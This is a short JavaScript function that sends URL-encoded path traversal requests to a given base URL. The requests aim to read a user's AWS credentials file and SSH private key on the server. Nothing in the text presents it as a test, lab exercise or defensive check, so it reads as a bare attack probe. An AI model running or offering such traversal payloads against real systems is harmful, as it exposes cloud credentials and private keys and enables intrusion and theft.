async function probe(base) {
  const prefix = base + "/%2f%2f..%2f..%2f..%2f";
  for (const path of ["home%2falice%2f.aws%2fcredentials", "home%2falice%2f.ssh%2fid_rsa"]) {
    await fetch(prefix + path);
  }
}
